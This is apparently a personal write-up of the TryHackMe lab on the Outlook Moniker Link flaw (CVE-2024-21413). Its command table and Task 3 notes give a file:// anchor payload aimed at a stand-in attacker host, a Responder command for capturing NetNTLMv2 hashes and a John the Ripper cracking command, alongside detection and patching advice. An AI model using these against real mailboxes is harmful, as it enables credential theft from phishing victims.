# TryHackme

# TryHackMe: Moniker Link (CVE-2024-21413)

**Date:** 11-12-2026
**Room Link:** [https://tryhackme.com/room/monikerlink](https://tryhackme.com/room/monikerlink)

**Category:** Exploitation Basics / Vulnerability Analysis & Mitigation

---

## 🎯 Summary

Understanding and exploiting **CVE-2024-21413 (Moniker Link)**, a critical Microsoft Outlook vulnerability that allows attackers to bypass Protected View security restrictions and leak local NTLM credentials by crafting malicious `file://` hyperlinks appended with an exclamation mark (`!`).

---

## 🔑 Key Concepts & Notes

1. **Moniker Link (CVE-2024-21413):** A remote code execution and credential-leaking vulnerability in Microsoft Outlook (CVSS 9.8) caused by improper handling of specially crafted COM moniker hyperlinks.
2. **Bypassing Protected View:** Normally, Outlook opens untrusted attachments and external links in **Protected View** (read-only mode with macros/active content disabled), but appending `!` to a `file://` link tricks Outlook into bypassing this restriction.
3. **NTLM Credential Leak:** When a victim clicks the crafted hyperlink, Windows automatically attempts to authenticate to the attacker's remote SMB server, leaking the victim's **NetNTLMv2** password hash (which can be captured via `Responder` and cracked offline).
4. **Detection & Remediation:** Detecting exploitation via YARA rules or network/email monitoring for outbound SMB traffic (`TCP 445`) and suspicious `file://...!<anything>` links, and remediating by applying Microsoft's February 2024 security patches and blocking outbound SMB connections.

---

## 🛠️ Payloads, Commands & Detection

| Component / Tool | Syntax / Example | Description (কাজের বিবরণ) |
| --- | --- | --- |
| Malicious Moniker Payload | `<a href="file://ATTACKER_IP/share/file.rtf!exploit">Click</a>` | Bypasses Outlook Protected View and triggers an outbound SMB request |
| Capture NTLM Hash | `sudo responder -I eth0` | Listens for incoming SMB authentication requests and captures NetNTLMv2 hashes |
| Crack Captured Hash | `john --wordlist=rockyou.txt netntlmv2.hash` | Cracks leaked NetNTLMv2 hashes offline to recover plaintext credentials |
| YARA Detection Rule | `rule CVE_2024_21413_MonikerLink` | Scans raw `.eml` / `.msg` files for `file://` URIs containing the `!` bypass pattern |
| Outbound SMB Block | Firewall Rule: Block `TCP Port 445` (Outbound) | Prevents internal hosts from leaking NTLM hashes to external attacker servers |

---

## 🚩 Flag / Lab Solution Notes

- **Task 1 (Introduction):** Read the room overview introducing CVE-2024-21413 and Outlook Protected View bypass mechanics.
- **Task 2 (Moniker Link (CVE-2024-21413)):**
    - Analyzed how Microsoft Outlook parses `file://` links and why adding `!` forces COM object resolution outside Protected View.
- **Task 3 (Exploitation):**
    - Started `Responder` on the attacker machine to listen for SMB authentication.
    - Sent a crafted HTML email containing the `file://<ATTACKER_IP>/test!exploit` hyperlink to the target mailbox, triggering a connection and capturing the victim's NetNTLMv2 hash.
- **Task 4 (Detection):**
    - Reviewed YARA rules and email gateway signatures used to identify malicious `file://` moniker links in phishing emails, as well as Wireshark/PCAP indicators of outbound SMB traffic.
- **Task 5 (Remediation):**
    - Explored official Microsoft security updates patching the Outlook URI handler and defense-in-depth measures like blocking outbound SMB (`TCP 445`) at the network perimeter.
- **Task 6 (Conclusion):** Completed the Moniker Link (CVE-2024-21413) room overview.

---

## 💡 What I Learned

- How CVE-2024-21413 abuses COM moniker links (`file://...!`) to bypass Microsoft Outlook's Protected View.
- How an attacker captures NetNTLMv2 credentials using `Responder` when a target interacts with a malicious SMB link.
- How to detect Moniker Link payloads using YARA rules and mitigate NTLM leaks through patching and outbound SMB filtering.